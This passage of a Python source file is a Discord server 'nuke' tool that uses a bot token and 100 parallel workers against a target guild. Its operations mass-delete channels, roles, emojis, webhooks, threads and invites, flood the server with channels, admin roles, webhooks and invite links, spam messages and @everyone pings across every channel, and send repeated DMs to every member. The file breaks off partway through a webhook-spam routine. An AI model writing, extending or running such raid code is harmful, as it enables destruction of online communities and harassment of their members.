⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⠀⠀⢰⣶⣶⣶⣤⣤⣶⣶⣶⣿⣿⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠁⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡆⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⢿⣿⣿⣿⣿⣿⡿⢿⣿⣿⣿⣿⣿⣿⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠰⠁⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⣹⣿⣿⠁⠀⣀⣽⣿⣿⣿⣿⣿⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣶⣾⣿⣿⣿⣿⣷⣼⣿⣿⣿⣿⣿⣿⣿⡆⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⡟⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⢀⣾⣿⣿⣿⣿⣿⣿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⠘⣿⣿⣿⣿⣿⣿⣿⡿⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢸⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⢸⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠈⢻⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠟⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠹⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⣿⣫⣛⣹⣷⣾⣿⣤⡤⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠻⢿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣷⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠉⠛⠻⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠿⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠈⠛⠿⠿⠿⢿⡿⠿⠿⠿⠟⠛⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
""",
]

BLOOD_DRIPS = [
    "    ░░▓▓█ ▓▒░  ░▒▓█▓▒ ░▒▓  ▓█▒░  ░▒▓█▓░",
    "    ░▒▓█  ▓▒▓░ ░▒▓█▓▒░░▒▓░ ▓█▒░ ░░▒▓█▓░",
    "    ▒▓█▓░  ▓█▒░ ▒▓█▓▒░ ▒▓░▓█▒░  ░▒▓█▓▒",
    "   ▒▓█▓░   ▓█▒ ▒▓█▓▒  ▒▓░ ▓█▒░  ░▒▓█▓▒",
]

TOOL_LOGO = [
    r" ███╗   ██╗██╗   ██╗██╗  ██╗███████╗",
    r" ████╗  ██║██║   ██║██║ ██╔╝██╔════╝",
    r" ██╔██╗ ██║██║   ██║█████╔╝ █████╗  ",
    r" ██║╚██╗██║██║   ██║██╔═██╗ ██╔══╝  ",
    r" ██║ ╚████║╚██████╔╝██║  ██╗███████╗",
    r" ╚═╝  ╚═══╝ ╚═════╝ ╚═╝  ╚═╝╚══════╝",
]

SUBTITLE = " REAPER EDITION  |  v7.0  |  100 Workers  |  55 ops"

BLOOD_CHARS = "▓▒░█▓▒░"


def _clear():
    os.system("cls" if os.name == "nt" else "clear")


def _animate_banner():
    """Full animated intro — skull + blood drip + logo pulse + name wave"""
    # Phase 1 — skull appear (flicker)
    for _ in range(3):
        _clear()
        lines = SKULL_FRAMES[0].split("\n")
        for i, line in enumerate(lines):
            shade = random.choice([R, M, Y]) if random.random() < 0.4 else R
            print(f"{shade}{B}{line}{RS}")
        time.sleep(0.08)
        _clear()
        time.sleep(0.04)

    # Phase 2 — skull stable + blood drip animate
    for frame in range(8):
        _clear()
        skull_lines = SKULL_FRAMES[0].split("\n")
        for i, line in enumerate(skull_lines):
            # random blood spatters on skull
            col = R if random.random() < 0.7 else M
            print(f"{col}{B}{line}{RS}")

        # blood drip
        drip_line = BLOOD_DRIPS[frame % len(BLOOD_DRIPS)]
        print(f"\n{R}{B}{drip_line}{RS}")
        # blood drops falling
        drops = ""
        for _ in range(50):
            if random.random() < 0.15:
                drops += f"{R}▓{RS}"
            elif random.random() < 0.25:
                drops += f"{M}▒{RS}"
            else:
                drops += " "
        print(f"  {drops}")
        time.sleep(0.12)

    # Phase 3 — logo wave
    colors_wave = [R, M, R, Y, R, M, R, Y, R]
    for wave in range(len(colors_wave)):
        _clear()
        # skull dimmed
        for line in SKULL_FRAMES[0].split("\n"):
            print(f"{R}{DIM}{line}{RS}")

        print()
        for i, logo_line in enumerate(TOOL_LOGO):
            col = colors_wave[(wave + i) % len(colors_wave)]
            print(f"{col}{B}{logo_line}{RS}")

        # subtitle wave
        sub = ""
        for j, ch in enumerate(SUBTITLE):
            col = colors_wave[(wave + j) % len(colors_wave)]
            sub += f"{col}{ch}"
        print(f"\n{sub}{RS}")
        time.sleep(0.1)

    # Phase 4 — final still + blood pulse
    for pulse in range(4):
        _clear()
        for line in SKULL_FRAMES[0].split("\n"):
            col = R if pulse % 2 == 0 else M
            print(f"{col}{B}{line}{RS}")
        print()
        for logo_line in TOOL_LOGO:
            print(f"{R}{B}{logo_line}{RS}")
        col2 = Y if pulse % 2 == 0 else W
        print(f"\n{col2}{B}{SUBTITLE}{RS}")
        # blood bar
        bar = ""
        for _ in range(55):
            bar += random.choice(["▓","▒","░","█"," "])
        print(f"\n{R}{bar}{RS}")
        time.sleep(0.15)

    # Final clean display
    _clear()
    for line in SKULL_FRAMES[0].split("\n"):
        print(f"{R}{B}{line}{RS}")
    print()
    for logo_line in TOOL_LOGO:
        print(f"{R}{B}{logo_line}{RS}")
    print(f"\n{Y}{B}{SUBTITLE}{RS}")
    print(f"{R}{'▓'*55}{RS}\n")
    time.sleep(0.5)


# ── Print lock ────────────────────────────────────────────────────────────────
_lock = threading.Lock()

def log(msg, color=G, prefix="✓"):
    with _lock:
        print(f"{color}{B}[{prefix}]{RS} {msg}")

def err(msg):  log(msg, R, "✗")
def info(msg): log(msg, C, "»")
def warn(msg): log(msg, Y, "!")

def _input_required(prompt):
    """Input that CANNOT be empty — loops until user types something"""
    while True:
        val = input(f"{C}{prompt}{RS}").strip()
        if val:
            return val
        print(f"{R}  [!] Required — cannot be empty{RS}")

def _input_int_required(prompt):
    """Integer input that cannot be empty"""
    while True:
        val = input(f"{C}{prompt}{RS}").strip()
        if val:
            try:
                return int(val)
            except ValueError:
                print(f"{R}  [!] Enter a number{RS}")
        else:
            print(f"{R}  [!] Required — cannot be empty{RS}")

# ═══════════════════════════════════════════════════════════════════════════════
#  ASYNC CORE
# ═══════════════════════════════════════════════════════════════════════════════

async def _req(sess, method, endpoint, json_data=None, retries=8):
    url = API + endpoint
    for attempt in range(retries):
        try:
            async with sess.request(method, url, headers=HEADERS,
                                    json=json_data, ssl=False) as r:
                if r.status == 429:
                    try:
                        body = await r.json(content_type=None)
                        wait = float(body.get("retry_after", 1.0))
                    except Exception:
                        wait = 1.0
                    await asyncio.sleep(wait + 0.05)
                    continue
                if r.status == 401:
                    err("Invalid token!"); return r.status, {}
                try:
                    body = await r.json(content_type=None)
                except Exception:
                    body = {}
                return r.status, body
        except aiohttp.ClientError:
            await asyncio.sleep(0.1 * (attempt + 1))
        except asyncio.TimeoutError:
            await asyncio.sleep(0.2)
    return 0, {}

async def aget(sess, ep):             return await _req(sess, "GET",    ep)
async def apost(sess, ep, j=None):   return await _req(sess, "POST",   ep, j)
async def adelete(sess, ep):         return await _req(sess, "DELETE", ep)
async def apatch(sess, ep, j=None):  return await _req(sess, "PATCH",  ep, j)
async def aput(sess, ep, j=None):    return await _req(sess, "PUT",    ep, j)

async def arun_parallel(items, coro_fn, workers=WORKERS):
    if not items:
        return []
    sem     = asyncio.Semaphore(workers)
    results = []
    r_lock  = asyncio.Lock()
    connector = aiohttp.TCPConnector(limit=0, ssl=False, ttl_dns_cache=300,
                                     enable_cleanup_closed=True)
    timeout = aiohttp.ClientTimeout(total=30, connect=10)
    async with aiohttp.ClientSession(connector=connector, timeout=timeout) as sess:
        async def bounded(item):
            async with sem:
                try:
                    r = await coro_fn(sess, item)
                    async with r_lock:
                        results.append(r)
                except Exception:
                    async with r_lock:
                        results.append(False)
        await asyncio.gather(*[bounded(item) for item in items])
    return results

def run(coro):
    import concurrent.futures
    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
        return pool.submit(asyncio.run, coro).result(timeout=600)

async def _make_sess():
    connector = aiohttp.TCPConnector(limit=0, ssl=False, ttl_dns_cache=300)
    timeout   = aiohttp.ClientTimeout(total=30, connect=10)
    return aiohttp.ClientSession(connector=connector, timeout=timeout)

# ═══════════════════════════════════════════════════════════════════════════════
#  FETCH HELPERS
# ═══════════════════════════════════════════════════════════════════════════════

async def _get_channels(sess):
    st, d = await aget(sess, f"/guilds/{GUILD_ID}/channels")
    return d if isinstance(d, list) else []

async def _get_roles(sess):
    st, d = await aget(sess, f"/guilds/{GUILD_ID}/roles")
    return d if isinstance(d, list) else []

async def _get_members(sess, limit=5000):
    all_m, after = [], 0
    while True:
        st, d = await aget(sess, f"/guilds/{GUILD_ID}/members?limit=1000&after={after}")
        if st != 200 or not isinstance(d, list) or not d:
            break
        all_m.extend(d)
        if len(d) < 1000 or len(all_m) >= limit:
            break
        after = d[-1]["user"]["id"]
    return all_m

async def _get_emojis(sess):
    st, d = await aget(sess, f"/guilds/{GUILD_ID}/emojis")
    return d if isinstance(d, list) else []

async def _get_webhooks(sess):
    st, d = await aget(sess, f"/guilds/{GUILD_ID}/webhooks")
    return d if isinstance(d, list) else []

async def _get_invites(sess):
    st, d = await aget(sess, f"/guilds/{GUILD_ID}/invites")
    return d if isinstance(d, list) else []

async def _get_stickers(sess):
    st, d = await aget(sess, f"/guilds/{GUILD_ID}/stickers")
    return d if isinstance(d, list) else []

async def _get_threads(sess):
    st, d = await aget(sess, f"/guilds/{GUILD_ID}/threads/active")
    return d.get("threads", []) if isinstance(d, dict) else []

async def _get_bans(sess):
    st, d = await aget(sess, f"/guilds/{GUILD_ID}/bans?limit=1000")
    return d if isinstance(d, list) else []

async def _bot_id(sess):
    st, d = await aget(sess, "/users/@me")
    return d.get("id", "") if st == 200 else ""

async def _get_messages(sess, ch_id, limit=100):
    st, d = await aget(sess, f"/channels/{ch_id}/messages?limit={limit}")
    return d if isinstance(d, list) else []

# ═══════════════════════════════════════════════════════════════════════════════
#  OPERATIONS — NO DEFAULTS, USER TYPES EVERYTHING
# ═══════════════════════════════════════════════════════════════════════════════

# ── 1. Delete all channels ────────────────────────────────────────────────────
async def _op1():
    sess = await _make_sess()
    async with sess:
        channels = await _get_channels(sess)
        if not channels:
            warn("No channels found"); return
        info(f"Deleting {len(channels)} channels...")
        async def fn(sess, ch):
            st, _ = await adelete(sess, f"/channels/{ch['id']}")
            if st in (200, 204):
                log(f"Deleted: #{ch.get('name','?')}"); return True
        results = await arun_parallel(channels, fn)
        log(f"Done — {sum(1 for r in results if r)}/{len(channels)} channels deleted")

def op_delete_channels(): run(_op1())

# ── 2. Delete all roles ───────────────────────────────────────────────────────
async def _op2():
    sess = await _make_sess()
    async with sess:
        roles = [r for r in await _get_roles(sess)
                 if not r.get("managed") and r["name"] != "@everyone"]
        if not roles:
            warn("No deletable roles found"); return
        info(f"Deleting {len(roles)} roles...")
        async def fn(sess, role):
            st, _ = await adelete(sess, f"/guilds/{GUILD_ID}/roles/{role['id']}")
            if st in (200, 204):
                log(f"Deleted: @{role['name']}"); return True
        results = await arun_parallel(roles, fn)
        log(f"Done — {sum(1 for r in results if r)}/{len(roles)} roles deleted")

def op_delete_roles(): run(_op2())

# ── 3. Delete all categories ──────────────────────────────────────────────────
async def _op3():
    sess = await _make_sess()
    async with sess:
        cats = [c for c in await _get_channels(sess) if c.get("type") == 4]
        if not cats:
            warn("No categories found"); return
        async def fn(sess, c):
            st, _ = await adelete(sess, f"/channels/{c['id']}")
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(cats, fn) if r)
        log(f"Deleted {n} categories")

def op_delete_categories(): run(_op3())

# ── 4. Delete all emojis ──────────────────────────────────────────────────────
async def _op4():
    sess = await _make_sess()
    async with sess:
        emojis = await _get_emojis(sess)
        if not emojis:
            warn("No emojis found"); return
        async def fn(sess, e):
            st, _ = await adelete(sess, f"/guilds/{GUILD_ID}/emojis/{e['id']}")
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(emojis, fn) if r)
        log(f"Deleted {n} emojis")

def op_delete_emojis(): run(_op4())

# ── 5. Delete all webhooks ────────────────────────────────────────────────────
async def _op5():
    sess = await _make_sess()
    async with sess:
        wh = await _get_webhooks(sess)
        if not wh:
            warn("No webhooks found"); return
        async def fn(sess, w):
            st, _ = await adelete(sess, f"/webhooks/{w['id']}")
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(wh, fn) if r)
        log(f"Deleted {n} webhooks")

def op_delete_webhooks(): run(_op5())

# ── 6. Delete all stickers ────────────────────────────────────────────────────
async def _op6():
    sess = await _make_sess()
    async with sess:
        stickers = await _get_stickers(sess)
        if not stickers:
            warn("No stickers found"); return
        async def fn(sess, s):
            st, _ = await adelete(sess, f"/guilds/{GUILD_ID}/stickers/{s['id']}")
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(stickers, fn) if r)
        log(f"Deleted {n} stickers")

def op_delete_stickers(): run(_op6())

# ── 7. Delete all threads ─────────────────────────────────────────────────────
async def _op7():
    sess = await _make_sess()
    async with sess:
        threads_list = await _get_threads(sess)
        if not threads_list:
            warn("No threads found"); return
        async def fn(sess, t):
            st, _ = await adelete(sess, f"/channels/{t['id']}")
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(threads_list, fn) if r)
        log(f"Deleted {n} threads")

def op_delete_threads(): run(_op7())

# ── 8. Delete all invites ─────────────────────────────────────────────────────
async def _op8():
    sess = await _make_sess()
    async with sess:
        invites = await _get_invites(sess)
        if not invites:
            warn("No invites found"); return
        async def fn(sess, inv):
            st, _ = await adelete(sess, f"/invites/{inv['code']}")
            return st in (200, 204)
        n = sum(1 for r in await arun_parallel(invites, fn) if r)
        log(f"Deleted {n} invites")

def op_delete_invites(): run(_op8())

# ── 9. Spam text channels ─────────────────────────────────────────────────────
async def _op9(name, count):
    items = [name] * count
    async def fn(sess, n):
        st, _ = await apost(sess, f"/guilds/{GUILD_ID}/channels",
                            {"name": n, "type": 0})
        if st == 201:
            log(f"Created: #{n}"); return True
    results = await arun_parallel(items, fn)
    log(f"Done — {sum(1 for r in results if r)}/{count} text channels created")

def op_spam_text_channels():
    name  = _input_required("Channel name: ")
    count = _input_int_required("Count: ")
    run(_op9(name, count))

# ── 10. Spam voice channels ───────────────────────────────────────────────────
async def _op10(name, count):
    items = [name] * count
    async def fn(sess, n):
        st, _ = await apost(sess, f"/guilds/{GUILD_ID}/channels",
                            {"name": n, "type": 2})
        return st == 201
    n = sum(1 for r in await arun_parallel(items, fn) if r)
    log(f"Created {n}/{count} voice channels")

def op_spam_voice_channels():
    name  = _input_required("Channel name: ")
    count = _input_int_required("Count: ")
    run(_op10(name, count))

# ── 11. Spam stage channels ───────────────────────────────────────────────────
async def _op11(name, count):
    items = [name] * count
    async def fn(sess, n):
        st, _ = await apost(sess, f"/guilds/{GUILD_ID}/channels",
                            {"name": n, "type": 13})
        return st == 201
    n = sum(1 for r in await arun_parallel(items, fn) if r)
    log(f"Created {n}/{count} stage channels")

def op_spam_stage():
    name  = _input_required("Stage name: ")
    count = _input_int_required("Count: ")
    run(_op11(name, count))

# ── 12. Spam categories ───────────────────────────────────────────────────────
async def _op12(name, count):
    items = [name] * count
    async def fn(sess, n):
        st, _ = await apost(sess, f"/guilds/{GUILD_ID}/channels",
                            {"name": n, "type": 4})
        return st == 201
    n = sum(1 for r in await arun_parallel(items, fn) if r)
    log(f"Created {n}/{count} categories")

def op_spam_categories():
    name  = _input_required("Category name: ")
    count = _input_int_required("Count: ")
    run(_op12(name, count))

# ── 13. Spam roles ────────────────────────────────────────────────────────────
async def _op13(name, count, perms):
    colors = [0xFF0000,0x00FF00,0x0000FF,0xFF00FF,0xFFFF00,0x00FFFF,0xFF8800,0x8800FF]
    items  = [(name, colors[i % len(colors)]) for i in range(count)]
    async def fn(sess, item):
        n, c = item
        st, _ = await apost(sess, f"/guilds/{GUILD_ID}/roles",
                            {"name": n, "color": c, "permissions": perms})
        if st == 200:
            log(f"Role: {n}"); return True
    n = sum(1 for r in await arun_parallel(items, fn) if r)
    log(f"Created {n}/{count} roles")

def op_spam_roles():
    name  = _input_required("Role name: ")
    count = _input_int_required("Count: ")
    print(f"{C}  Permissions: 8=Admin | 0=None | custom bitfield{RS}")
    perms = _input_required("Permissions (e.g. 8): ")
    run(_op13(name, count, perms))

# ── 14. Spam webhooks ─────────────────────────────────────────────────────────
async def _op14(name, count):
    sess = await _make_sess()
    async with sess:
        channels = [c for c in await _get_channels(sess) if c.get("type") == 0]
        if not channels:
            err("No text channels found — create some first"); return
        pairs = [(ch["id"], name) for ch in channels for _ in range(count)]
        async def fn(sess, item):
            ch_id, n = item
            st, _ = await apost(sess, f"/channels/{ch_id}/webhooks", {"name": n})
            return st == 200
        n = sum(1 for r in await arun_parallel(pairs, fn) if r)
        log(f"Created {n} webhooks across {len(channels)} channels")

def op_spam_webhooks():
    name  = _input_required("Webhook name: ")
    count = _input_int_required("Count per channel: ")
    run(_op14(name, count))

# ── 15. Spam invite links ─────────────────────────────────────────────────────
async def _op15(ch_count, per_ch):
    sess = await _make_sess()
    async with sess:
        channels = [c for c in await _get_channels(sess) if c.get("type") == 0][:ch_count]
        if not channels:
            err("No channels"); return
        links = []
        pairs = [(ch["id"],) for ch in channels for _ in range(per_ch)]
        async def fn(sess, item):
            st, inv = await apost(sess, f"/channels/{item[0]}/invites",
                                  {"max_age": 0, "max_uses": 0})
            if st == 200:
                links.append(f"discord.gg/{inv['code']}"); return True
        await arun_parallel(pairs, fn)
        for l in links:
            print(f"  {G}{l}{RS}")
        log(f"Created {len(links)} invite links")

def op_spam_invites():
    ch_count = _input_int_required("How many channels to use: ")
    per_ch   = _input_int_required("Invites per channel: ")
    run(_op15(ch_count, per_ch))

# ── 16. Spam messages — 1 channel ────────────────────────────────────────────
async def _op16(ch_id, msg, count):
    items = [msg] * count
    async def fn(sess, m):
        st, _ = await apost(sess, f"/channels/{ch_id}/messages", {"content": m})
        return st == 200
    n = sum(1 for r in await arun_parallel(items, fn) if r)
    log(f"Sent {n}/{count} messages")

def op_spam_messages_channel():
    ch_id = _input_required("Channel ID: ")
    msg   = _input_required("Message: ")
    count = _input_int_required("Count: ")
    run(_op16(ch_id, msg, count))

# ── 17. Spam messages — all channels ─────────────────────────────────────────
async def _op17(msg, count):
    sess = await _make_sess()
    async with sess:
        channels = [c for c in await _get_channels(sess) if c.get("type") == 0]
        if not channels:
            err("No text channels"); return
        pairs = [(ch["id"], msg) for ch in channels for _ in range(count)]
        info(f"Sending {len(pairs)} msgs across {len(channels)} channels...")
        async def fn(sess, item):
            ch_id, m = item
            st, _ = await apost(sess, f"/channels/{ch_id}/messages", {"content": m})
            return st == 200
        n = sum(1 for r in await arun_parallel(pairs, fn) if r)
        log(f"Sent {n}/{len(pairs)} messages")

def op_spam_all_channels():
    msg   = _input_required("Message: ")
    count = _input_int_required("Count per channel: ")
    run(_op17(msg, count))

# ── 18. Spam @everyone ────────────────────────────────────────────────────────
async def _op18(msg, count, ch_limit):
    sess = await _make_sess()
    async with sess:
        channels = [c for c in await _get_channels(sess) if c.get("type") == 0][:ch_limit]
        if not channels:
            err("No channels"); return
        pairs = [(ch["id"], msg) for ch in channels for _ in range(count)]
        async def fn(sess, item):
            st, _ = await apost(sess, f"/channels/{item[0]}/messages",
                                {"content": item[1]})
            return st == 200
        n = sum(1 for r in await arun_parallel(pairs, fn) if r)
        log(f"Spammed {n} times across {len(channels)} channels")

def op_spam_everyone():
    msg      = _input_required("Message (include @everyone if wanted): ")
    count    = _input_int_required("Count per channel: ")
    ch_limit = _input_int_required("Max channels to use: ")
    run(_op18(msg, count, ch_limit))

# ── 19. DM spam all members ───────────────────────────────────────────────────
async def _op19(msg, count):
    sess = await _make_sess()
    async with sess:
        members = await _get_members(sess)
        info(f"DMing {len(members)} members...")
        async def fn(sess, m):
            uid = m["user"]["id"]
            st, dm = await apost(sess, "/users/@me/channels", {"recipient_id": uid})
            if st != 200:
                return False
            for _ in range(count):
                await apost(sess, f"/channels/{dm['id']}/messages", {"content": msg})
            return True
        n = sum(1 for r in await arun_parallel(members, fn, workers=10) if r)
        log(f"DMed {n}/{len(members)} members")

def op_spam_dm():
    msg   = _input_required("DM message: ")
    count = _input_int_required("Messages per person: ")
    run(_op19(msg, count))

# ── 20. Spam emoji messages ───────────────────────────────────────────────────
async def _op20(ch_id, emoji, count, repeat):
    items = [emoji] * count
    async def fn(sess, e):
        st, _ = await apost(sess, f"/channels/{ch_id}/messages",
                            {"content": e * repeat})
        return st == 200
    n = sum(1 for r in await arun_parallel(items, fn) if r)
    log(f"Sent {n}/{count} emoji messages")

def op_spam_emoji_msg():
    ch_id  = _input_required("Channel ID: ")
    emoji  = _input_required("Emoji/text to repeat: ")
    repeat = _input_int_required("Repeat per message (e.g. 20): ")
    count  = _input_int_required("Message count: ")
    run(_op20(ch_id, emoji, count, repeat))

# ── 21. Webhook message spammer ───────────────────────────────────────────────
async def _op21(msg, wh_name, count):
    sess = await _make_sess()
    async with sess:
        webhooks = await _get_webhooks(sess)
        if not webhooks:
